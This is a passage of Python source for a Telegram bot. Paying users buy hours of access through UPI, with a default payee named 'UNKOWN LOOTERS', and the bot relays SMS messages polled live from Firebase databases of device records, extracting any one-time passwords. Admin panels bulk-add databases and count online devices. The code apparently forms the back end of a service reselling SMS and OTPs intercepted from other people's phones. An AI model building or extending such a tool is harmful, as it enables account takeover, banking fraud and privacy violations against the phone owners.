            await update.message.reply_text(
                f"{pe('warn')} Invite / join URL missing.\n"
                f"Private format: <code>-100id|Label|https://t.me/+xxx</code>",
                parse_mode="HTML")
            return

        REQUIRED_CHANNELS.append({
            "id": str(channel_id),
            "label": title,
            "url": join_url,
            "private": bool(is_private),
        })
        _save_required_channels()
        context.user_data.pop("admin_action", None)
        kind = "PRIVATE" if is_private else "PUBLIC"
        await update.message.reply_text(
            f"{pe('check')} Force-join channel added ({kind}): <b>{html_escape(title)}</b>\n"
            f"ID: <code>{html_escape(str(channel_id))}</code>\n"
            f"{pe('pin')} Membership check: getChatMember "
            f"(join-request pending = not joined).",
            parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    # ---------- BULK ADD FIREBASE ----------
    if action == "bulk_firebase":
        lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
        # also split by comma / space for single-line bulk
        urls_raw = []
        for ln in lines:
            if "," in ln:
                urls_raw.extend([x.strip() for x in ln.split(",") if x.strip()])
            else:
                urls_raw.append(ln)
        added = 0
        skipped = 0
        dead = 0
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
        try:
            for raw_u in urls_raw:
                if len(global_fb_list) >= MAX_FIREBASES:
                    break
                url = normalize_fb_url(raw_u)
                if not url:
                    skipped += 1
                    continue
                if any(u == url for u, _ in global_fb_list):
                    skipped += 1
                    continue
                try:
                    clients, _ = await _try_fetch_clients(session, url)
                    if not clients:
                        dead += 1
                        continue
                except Exception:
                    dead += 1
                    continue
                new_tag = f"FB{len(global_fb_list) + 1}"
                global_fb_list.append((url, new_tag))
                added += 1
        finally:
            await session.close()
        if added:
            _save_global_firebases()
            await refresh_global_device_cache()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"{pe('check')} <b>Bulk Firebase done</b>\n\n"
            f"Added: <code>{added}</code>\n"
            f"Skipped/dup: <code>{skipped}</code>\n"
            f"Dead: <code>{dead}</code>\n"
            f"Total: <code>{len(global_fb_list)}/{MAX_FIREBASES}</code>",
            parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    # ---------- BROADCAST ----------
    if action == "broadcast":
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid, text=text)
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("broadcast failed for %s: %s", target_uid, exc)
        await update.message.reply_text(
            f"📢 Broadcast complete.\n\n✅ Sent: {sent}\n❌ Failed: {failed}",
            reply_markup=admin_panel_kb())
        return

    # ---------- ADD PACKAGE: price hours [label] ----------
    if action == "pkg_add":
        parts = text.split(maxsplit=2)
        if len(parts) < 2:
            await update.message.reply_text(
                "❌ Format: `<price> <hours> [label]`\n"
                "Example: `50 5 Basic Plan`",
                parse_mode="Markdown", reply_markup=admin_back_kb())
            return
        try:
            price = float(parts[0])
            hours = float(parts[1])
        except ValueError:
            await update.message.reply_text(
                "❌ Invalid price/hours.\nExample: `50 5`",
                parse_mode="Markdown", reply_markup=admin_back_kb())
            return
        if price <= 0 or hours <= 0:
            await update.message.reply_text(
                "❌ Price aur hours 0 se bade hone chahiye.",
                reply_markup=admin_back_kb())
            return
        label = parts[2].strip() if len(parts) > 2 else f"₹{price:g} / {hours:g}h"
        pkg = {
            "id": _next_package_id(),
            "price": round(price, 2),
            "hours": round(hours, 2),
            "label": label[:40],
            "active": True,
        }
        BUY_PACKAGES.append(pkg)
        _save_packages()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ *Package Added*\n\n"
            f"🆔 `{pkg['id']}`\n"
            f"💰 Price: `₹{pkg['price']:g}`\n"
            f"⏳ Hours: `{pkg['hours']:g}`\n"
            f"🏷 Label: `{pkg['label']}`",
            parse_mode="Markdown", reply_markup=admin_packages_kb())
        return

    # ---------- EDIT PACKAGE: price hours [label] ----------
    if action == "pkg_edit":
        pkg_id = context.user_data.get("edit_pkg_id")
        pkg = _get_package(pkg_id) if pkg_id else None
        if not pkg:
            context.user_data.pop("admin_action", None)
            context.user_data.pop("edit_pkg_id", None)
            await update.message.reply_text(
                "❌ Package not found.", reply_markup=admin_packages_kb())
            return
        parts = text.split(maxsplit=2)
        if len(parts) < 2:
            await update.message.reply_text(
                "❌ Format: `<price> <hours> [label]`\n"
                "Example: `99 12 Premium`",
                parse_mode="Markdown", reply_markup=admin_back_kb())
            return
        try:
            price = float(parts[0])
            hours = float(parts[1])
        except ValueError:
            await update.message.reply_text(
                "❌ Invalid price/hours.", reply_markup=admin_back_kb())
            return
        if price <= 0 or hours <= 0:
            await update.message.reply_text(
                "❌ Price aur hours 0 se bade hone chahiye.",
                reply_markup=admin_back_kb())
            return
        pkg["price"] = round(price, 2)
        pkg["hours"] = round(hours, 2)
        if len(parts) > 2 and parts[2].strip():
            pkg["label"] = parts[2].strip()[:40]
        else:
            pkg["label"] = f"₹{pkg['price']:g} / {pkg['hours']:g}h"
        _save_packages()
        context.user_data.pop("admin_action", None)
        context.user_data.pop("edit_pkg_id", None)
        await update.message.reply_text(
            f"✅ *Package Updated*\n\n"
            f"🆔 `{pkg['id']}`\n"
            f"💰 Price: `₹{pkg['price']:g}`\n"
            f"⏳ Hours: `{pkg['hours']:g}`\n"
            f"🏷 Label: `{pkg['label']}`",
            parse_mode="Markdown", reply_markup=admin_packages_kb())
        return

    # ---------- SET UPI ----------
    if action == "upi_set":
        upi = text.strip()
        if not re.fullmatch(r"[a-zA-Z0-9.\-_]{2,256}@[a-zA-Z]{2,64}", upi):
            await update.message.reply_text(
                "❌ Invalid UPI.\nExample: `name@upi` / `9876543210@paytm`",
                parse_mode="Markdown", reply_markup=admin_upi_kb())
            return
        UPI_CONFIG["upi_id"] = upi
        if not UPI_CONFIG.get("payee_name"):
            UPI_CONFIG["payee_name"] = "UNKOWN LOOTERS"
        _save_upi_config()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ UPI set: `{upi}`",
            parse_mode="Markdown", reply_markup=admin_upi_kb())
        return

    # ---------- SET REFERRAL HOURS ----------
    if action == "ref_hours":
        try:
            hours = float(text.strip().replace(",", "."))
        except ValueError:
            await update.message.reply_text(
                "❌ Sirf number bhejein.\nExample: `3` ya `1.5`",
                parse_mode="Markdown", reply_markup=admin_back_kb())
            return
        try:
            saved = set_referral_hours(hours)
        except ValueError as exc:
            await update.message.reply_text(
                f"❌ {exc}", reply_markup=admin_back_kb())
            return
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ *Referral Hours Updated*\n\n"
            f"🎁 1 Refer = `{saved:g}` Hours\n\n"
            f"Ab users ko text mein yahi dikhega aur "
            f"refer karne par yahi hours milenge.",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    # ---------- SET JOINING BONUS ----------
    if action == "join_bonus":
        try:
            hours = float(text.strip().replace(",", "."))
        except ValueError:
            await update.message.reply_text(
                "❌ Sirf number bhejein.\nExample: `1` ya `0` (off)",
                parse_mode="Markdown", reply_markup=admin_back_kb())
            return
        try:
            saved = set_joining_bonus_hours(hours)
        except ValueError as exc:
            await update.message.reply_text(
                f"❌ {exc}", reply_markup=admin_back_kb())
            return
        context.user_data.pop("admin_action", None)
        if saved <= 0:
            msg = (
                "✅ *Joining Bonus OFF*\n\n"
                "Naye users ko ab starting bonus nahi milega."
            )
        else:
            msg = (
                f"✅ *Joining Bonus Updated*\n\n"
                f"🎉 New user /start par `{saved:g}` hours payega."
            )
        await update.message.reply_text(
            msg, parse_mode="Markdown", reply_markup=admin_panel_kb())
        return


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)
    elif "force_join_captcha" in context.user_data:
        await captcha_input(update, context)
    elif context.user_data.get("awaiting_payment_proof"):
        await update.message.reply_text(
            _bold_blockquote(
                "⚠️ 𝗦𝗘𝗡𝗗 𝗦𝗖𝗥𝗘𝗘𝗡𝗦𝗛𝗢𝗧\n\n"
                "📌 Payment screenshot bhejein\n"
                "📝 Image ke 𝗰𝗮𝗽𝘁𝗶𝗼𝗻 mein 𝟭𝟮-𝗱𝗶𝗴𝗶𝘁 𝗨𝗧𝗥 likhein."),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [styled_button("🔙 𝗖𝗔𝗡𝗖𝗘𝗟", "buy_packages", "danger")],
            ]),
        )
    else:
        pass


async def payment_proof_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """User submits payment screenshot + UTR in caption."""
    if not update.message or not update.effective_user:
        return
    uid = update.effective_user.id
    if not context.user_data.get("awaiting_payment_proof"):
        return

    pkg_id = context.user_data.get("payment_pkg_id")
    pkg = _get_package(pkg_id) if pkg_id else None
    if not pkg or not pkg.get("active", True):
        context.user_data.pop("awaiting_payment_proof", None)
        context.user_data.pop("payment_pkg_id", None)
        await update.message.reply_text(
            _bold_blockquote("❌ 𝗣𝗔𝗖𝗞𝗔𝗚𝗘 𝗡𝗢𝗧 𝗔𝗩𝗔𝗜𝗟𝗔𝗕𝗟𝗘"),
            parse_mode="HTML",
            reply_markup=buy_packages_kb())
        return

    caption = (update.message.caption or "").strip()
    if not _is_valid_utr(caption):
        await update.message.reply_text(
            _bold_blockquote(
                "⚠️ 𝗨𝗧𝗥 𝗥𝗘𝗤𝗨𝗜𝗥𝗘𝗗\n\n"
                "📌 Image ke 𝗰𝗮𝗽𝘁𝗶𝗼𝗻 mein 𝟭𝟮 𝗱𝗶𝗴𝗶𝘁𝘀 ka 𝗨𝗧𝗥 lagakar send karo.\n\n"
                "Example caption: `123456789012`"),
            parse_mode="HTML")
        return

    utr = re.sub(r"\D", "", caption)
    # duplicate UTR check
    for pid, pref in PAYMENT_REQUESTS.items():
        if str(pref.get("utr")) == utr and pref.get("status") in ("pending", "approved"):
            await update.message.reply_text(
                _bold_blockquote(
                    "⚠️ 𝗗𝗨𝗣𝗟𝗜𝗖𝗔𝗧𝗘 𝗨𝗧𝗥\n\n"
                    "Yeh UTR already use ho chuka hai."),
                parse_mode="HTML")
            return

    photo = update.message.photo[-1]
    file_id = photo.file_id
    pay_id = _next_payment_id()
    PAYMENT_REQUESTS[pay_id] = {
        "id": pay_id,
        "user_id": uid,
        "username": update.effective_user.username or "",
        "first_name": update.effective_user.first_name or "User",
        "pkg_id": pkg["id"],
        "price": pkg["price"],
        "hours": pkg["hours"],
        "label": pkg.get("label") or "",
        "utr": utr,
        "photo_file_id": file_id,
        "status": "pending",
        "created_at": time.time(),
    }
    _save_payments()
    context.user_data.pop("awaiting_payment_proof", None)
    context.user_data.pop("payment_pkg_id", None)

    await update.message.reply_text(
        _bold_blockquote(
            "✅ 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗥𝗘𝗤𝗨𝗘𝗦𝗧 𝗦𝗨𝗕𝗠𝗜𝗧𝗧𝗘𝗗\n\n"
            "⏳ Your payment request has been submitted successfully.\n"
            "⌛ Wait For Admin Approval."),
        parse_mode="HTML",
        reply_markup=payment_submitted_kb(),
    )

    # Notify all admins
    admin_caption = (
        f"💳 *New Payment Request*\n\n"
        f"🆔 Request: `{pay_id}`\n"
        f"👤 User: `{uid}`\n"
        f"🏷 Name: {html_escape(update.effective_user.first_name or 'User')}\n"
        f"🔗 Username: @{(update.effective_user.username or '—')}\n"
        f"💰 Amount: `₹{pkg['price']:g}`\n"
        f"⏳ Hours: `{pkg['hours']:g}`\n"
        f"📦 Package: `{pkg.get('label') or pkg['id']}`\n"
        f"🔢 UTR: `{utr}`"
    )
    for admin_id in ADMIN_IDS:
        try:
            await context.bot.send_photo(
                chat_id=admin_id,
                photo=file_id,
                caption=admin_caption,
                parse_mode="Markdown",
                reply_markup=admin_payment_action_kb(pay_id),
            )
        except Exception as exc:
            logger.warning("could not notify admin %s: %s", admin_id, exc)


# ============================================================
# SMS MONITOR
# ============================================================
async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(message_ids if message_ids is not None
               else state.get("sent_message_ids", []))
    if not ids:
        return
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception as exc:
            logger.info("could not delete SMS %s: %s", message_id, exc)
    if message_ids is None:
        state["sent_message_ids"] = []


async def _delete_monitor_status_message(bot, uid: int, chat_id: int):
    state = sms_monitor_state.get(uid, {})
    message_id = state.get("monitor_message_id")
    if not message_id:
        return
    try:
        await bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception as exc:
        logger.info("could not delete monitor status %s: %s", message_id, exc)
    state.pop("monitor_message_id", None)


def touch_sms_monitor(uid: int):
    """Reset idle timer whenever user taps a button."""
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            message_ids = list(state.get("sent_message_ids", []))
            if message_ids:
                asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, message_ids))
            asyncio.create_task(_delete_monitor_status_message(bot, uid, chat_id))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime",
                  "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str,
                             unlimited: bool = False,
                             baseline_fingerprints=None,
                             fb_url: str = "", task_token=None, state: dict = None):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    real_cid = device_id
    resolved_fb_url = fb_url
    stop_reason = None
    try:
        tag, real_cid = _parse_prefixed(device_id)
        if not resolved_fb_url:
            resolved_fb_url = (
                (state or {}).get("fb_url")
                or sms_monitor_state.get(uid, {}).get("fb_url")
                or _find_fb_url_by_tag(uid, tag))
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(
            resolved_fb_url, f"messages/{real_cid}",
            query='orderBy="$key"&limitToLast=50')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            current_state = sms_monitor_state.get(uid)
            if current_state is None or current_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_activity = current_state.get("last_activity", started)
                if (time.monotonic() - last_activity) >= SMS_MONITOR_IDLE_TIMEOUT:
                    stop_reason = "idle"
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                stop_reason = "revoked"
                break
            data, status, err = await fb_get_json(session, url_with_query,
                                                   retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, err = await fb_get_json(session, url_plain,
                                                       retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in current_fps
                        if fp not in seen_fingerprints]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m)
                if not body:
                    body = "(no message body)"
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                alert_lines = [
                    "💬 ʟɪᴠᴇ ꜱᴍꜱ ʀᴇᴄᴇɪᴠᴇᴅ!",
                    "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                    "",
                    f"📱 ꜰrom: {sender}",
                    f"⏱️ ᴛime: {when}",
                    "",
                    f"{body}",
                ]
                if otp:
                    alert_lines.extend(["", f"🔑 ᴏᴛᴘ ᴅᴇᴛᴇᴄᴛᴇᴅ: `{otp}`"])
                alert_text = "\n".join(alert_lines)
                try:
                    sent_message = await bot.send_message(
                        chat_id=chat_id,
                        text=_bold_blockquote(alert_text),
                        parse_mode="HTML")
                    seen_fingerprints.add(fp)
                    state = sms_monitor_state.get(uid)
                    if state is not None and state is current_state:
                        state.setdefault("sent_message_ids", []).append(
                            sent_message.message_id)
                except Exception as e:
                    logger.error("[SMS MONITOR] notify error uid=%s err=%r",
                                 uid, e, exc_info=True)
            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)

        if not unlimited:
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=("⏱️ *SMS Monitor Auto-Stopped*\n\n"
                          "✅ Time poora ho gaya.\n"
                          "▶️ Dobara GENERATE NUMBER dabao."),
                    parse_mode="Markdown", reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"auto-stop notify: {e}")
        elif stop_reason == "idle":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⏱️ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗔𝗨𝗧𝗢-𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝟭𝟬 𝗺𝗶𝗻𝘂𝘁𝗲𝘀 𝘀𝗲 𝗸𝗼𝗶 𝗯𝘂𝘁𝘁𝗼𝗻 𝗻𝗮𝗵𝗶 𝗱𝗮𝗯𝗮𝘆𝗮\n\n"
                        "🔄 𝗔𝗰𝗰𝗲𝘀𝘀 𝗮𝗴𝗮𝗶𝗻 𝗸𝗲 𝗹𝗶𝘆𝗲 /start 𝗱𝗮𝗯𝗮𝗼 𝗮𝘂𝗿 𝗻𝗮𝘆𝗮 𝗺𝗼𝗻𝗶𝘁𝗼𝗿 𝘀𝘁𝗮𝗿𝘁 𝗸𝗮𝗿𝗼."),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"idle-stop notify: {e}")
        elif stop_reason == "revoked":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote(
                        "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                        "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝘃𝗼𝗸𝗲𝗱.\n\n"
                        "🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗮𝗻𝗱 𝘀𝗲𝗻𝗱 /start"),
                    parse_mode="HTML",
                    reply_markup=connect_inline_kb())
            except Exception as e:
                logger.error(f"revoke-stop notify: {e}")
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error("[SMS MONITOR] crashed uid=%s err=%r", uid, e, exc_info=True)
    finally:
        try:
            await session.close()
        except Exception:
            pass
        current_state = sms_monitor_state.get(uid)
        if current_state is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str,
                       unlimited: bool = False, baseline_fingerprints=None,
                       fb_url: str = ""):
    stop_sms_monitor(uid)
    task_token = object()
    now = time.monotonic()
    state = {
        "device_id": device_id, "chat_id": chat_id,
        "sent_message_ids": [], "bot": bot, "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url, "task_token": task_token,
        "last_activity": now,
    }
    sms_monitor_state[uid] = state
    task = asyncio.create_task(_sms_monitor_loop(
        bot, uid, chat_id, device_id, unlimited=unlimited,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=fb_url, task_token=task_token, state=state))
    sms_monitor_tasks[uid] = task
    logger.info("[SMS MONITOR] started uid=%s device=%s fb_url=%s baseline_count=%d",
                uid, device_id, fb_url, len(baseline_fingerprints or ()))


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0], parts[1]
    return "", device_id


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# ADMIN CALLBACKS
# ============================================================
def _admin_only(uid: int) -> bool:
    return uid in ADMIN_IDS


async def _admin_show_firebases(q):
    text = _build_admin_fb_text()
    await q.edit_message_text(text, parse_mode="Markdown",
                              reply_markup=admin_firebases_kb())
    await _start_admin_panel_live_task(
        q.bot, q.from_user.id, q.message.chat_id, q.message.message_id)


async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, maintenance_mode, captcha_enabled, _last_refresh_time
    q = update.callback_query
    uid = q.from_user.id
    if not _admin_only(uid):
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer()
    data = q.data

    if not (data == "admin_manage_fb"
            or data.startswith("admin_fb_refresh:")
            or data.startswith("admin_fb_info:")
            or data.startswith("admin_fb_delete:")):
        _stop_admin_panel_live_task(uid)

    # ---------- GIFT ACCESS MENU ----------
    if data == "admin_gift_access":
        await q.edit_message_text(
            "🎁 *Gift Access*\n\n"
            "Kaise gift karna hai?\n\n"
            "👤 *Single User* — ek user ko hours ke hisaab se access do\n"
            "👥 *All Users* — sabhi users ko same hours do\n\n"
            "Neeche se option chuno:",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_single":
        context.user_data["admin_action"] = "gift_single"
        await q.edit_message_text(
            "👤 *Gift Single User*\n\n"
            "Format bhejein:\n"
            "`<user_id> <hours>`\n\n"
            "Example:\n"
            "`123456789 5`\n\n"
            "Iska matlab: user 123456789 ko 5 ghante ka access.\n\n"
            "📌 *Hours float bhi ho sakte hain* (e.g. `0.5` = 30 min)",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_gift_all":
        context.user_data["admin_action"] = "gift_all"
        await q.edit_message_text(
            "👥 *Gift All Users*\n\n"
            f"Sirf hours likh kar bhejein.\n"
            f"Total users: `{len(known_users)}`\n\n"
            "Example:\n"
            "`5`\n\n"
            "Iska matlab: sabhi users ko 5 ghante ka access.\n\n"
            "📌 *Hours float bhi ho sakte hain* (e.g. `0.5` = 30 min)",
            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_toggle_maintenance":
        maintenance_mode = not maintenance_mode
        _save_maintenance_mode()
        notice = (_bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
                  if maintenance_mode
                  else _bold_blockquote("✅ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗙𝗙"))
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid,
                                                text=notice, parse_mode="HTML")
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("maintenance notice failed for %s: %s", target_uid, exc)
        await q.edit_message_text(
            f"{notice}\n\n📨 Sent: {sent}\n❌ Failed: {failed}",
            parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if data == "admin_toggle_captcha":
        captcha_enabled = not captcha_enabled
        _save_captcha_enabled()
        await q.edit_message_text(
            f"🔐 Captcha: {'ON' if captcha_enabled else 'OFF'}",
            reply_markup=admin_panel_kb())
        return

    if data == "admin_back":
        context.user_data.pop("admin_action", None)
        await q.edit_message_text(
            "🛠 *Admin Panel*\n\nSelect an action:",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if data == "admin_stats":
        await q.edit_message_text(
            "📊 *Bot Statistics*\n\n"
            f"👥 Total users: `{len(known_users)}`\n"
            f"🔗 Firebases: `{len(global_fb_list)}`\n"
            f"🔗 Force-join channels: `{len(REQUIRED_CHANNELS)}`\n"
            f"💾 Active sessions: `{len(user_sessions)}`\n"
            f"📨 Active SMS monitors: `{len(sms_monitor_tasks)}`\n"
            f"🔐 Captcha: `{'ON' if captcha_enabled else 'OFF'}`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_add_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True)
            return
        context.user_data["admin_action"] = "add_firebase"
        await q.edit_message_text(
            f"{pe('zap')} <b>Add Firebase</b>\n\n"
            "Firebase Realtime Database URL bhejein.\n"
            "Example: <code>https://xxx-default-rtdb.firebaseio.com</code>",
            parse_mode="HTML", reply_markup=admin_back_kb())
        return

    if data == "admin_bulk_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True)
            return
        context.user_data["admin_action"] = "bulk_firebase"
        await q.edit_message_text(
            f"{pe('rocket')} <b>Bulk Add Firebase</b>\n\n"
            "Har line pe 1 URL bhejo (ya comma-separated).\n"
            f"Limit: <code>{MAX_FIREBASES}</code> total.\n\n"
            "<code>https://a-default-rtdb.firebaseio.com\n"
            "https://b-default-rtdb.firebaseio.com</code>",
            parse_mode="HTML", reply_markup=admin_back_kb())
        return

    if data == "admin_fb_clear_all":
        n = len(global_fb_list)
        global_fb_list.clear()
        _save_global_firebases()
        try:
            await refresh_global_device_cache()
        except Exception:
            pass
        await q.edit_message_text(
            f"{pe('alert')} <b>All Firebases removed</b>\n\nDeleted: <code>{n}</code>",
            parse_mode="HTML", reply_markup=admin_firebases_kb())
        return

    if data == "admin_manage_fb":
        await _admin_show_firebases(q)
        return

    if data.startswith("admin_fb_refresh:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            await q.edit_message_text(f"⏳ Refreshing `{tag}`...")
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            text = _build_admin_fb_text()
            await q.edit_message_text(text, parse_mode="Markdown",
                                      reply_markup=admin_firebases_kb())
            await _start_admin_panel_live_task(
                context.bot, uid, q.message.chat_id, q.message.message_id)
        except Exception as e:
            logger.error("admin_fb_refresh: %s", e)
            await q.edit_message_text("❌ Refresh failed.",
                                      reply_markup=admin_firebases_kb())
        return

    if data.startswith("admin_fb_delete:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await q.edit_message_text(
                f"🗑 *Deleted*\n\nRemoved: `{removed[1]}`\n"
                f"Remaining: {len(global_fb_list)}/{MAX_FIREBASES}",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_delete: %s", e)
            await q.answer("Delete failed.", show_alert=True)
        return

    if data.startswith("admin_fb_info:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            url, tag = global_fb_list[idx]
            per_fb = global_device_cache.get("per_fb", {}) or {}
            counts = per_fb.get(tag) or {}
            online = int(counts.get("online", 0))
            offline = int(counts.get("offline", 0))
            await q.edit_message_text(
                f"📋 *{tag}*\n\n"
                f"🟢 Online: `{online}`\n🔴 Offline: `{offline}`\n"
                f"📊 Total: `{online + offline}`\n"
                f"🕒 `{global_device_cache.get('updated_at', '')}`",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_info: %s", e)
            await q.answer("Load failed.", show_alert=True)
        return

    # ---------- BUY PACKAGES ADMIN ----------
    if data == "admin_packages":
        if BUY_PACKAGES:
            lines = ["🛒 *Buy Packages*\n"]
            for p in BUY_PACKAGES:
                st = "🟢" if p.get("active", True) else "🔴"
                lines.append(
                    f"{st} `{p['id']}` — ₹{p['price']:g} / {p['hours']:g}h — {p.get('label','')}"
                )
            text = "\n".join(lines)
        else:
            text = "🛒 *Buy Packages*\n\nNo packages yet. Add one."
        await q.edit_message_text(text, parse_mode="Markdown",
                                  reply_markup=admin_packages_kb())
        return

    if data == "admin_pkg_add":
        context.user_data["admin_action"] = "pkg_add"
        await q.edit_message_text(
            "➕ *Add Package*\n\n"
            "Format:\n"
            "`<price> <hours> [label]`\n\n"
            "Example:\n"
            "`50 5 Basic Plan`\n"
            "`99 12`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_pkg_edit:"):
        pkg_id = data.split(":", 1)[1]
        pkg = _get_package(pkg_id)
        if not pkg:
            await q.answer("Package not found.", show_alert=True)
            return
        context.user_data["admin_action"] = "pkg_edit"
        context.user_data["edit_pkg_id"] = pkg_id
        await q.edit_message_text(
            f"✏️ *Edit Package* `{pkg_id}`\n\n"
            f"Current: ₹{pkg['price']:g} / {pkg['hours']:g}h\n"
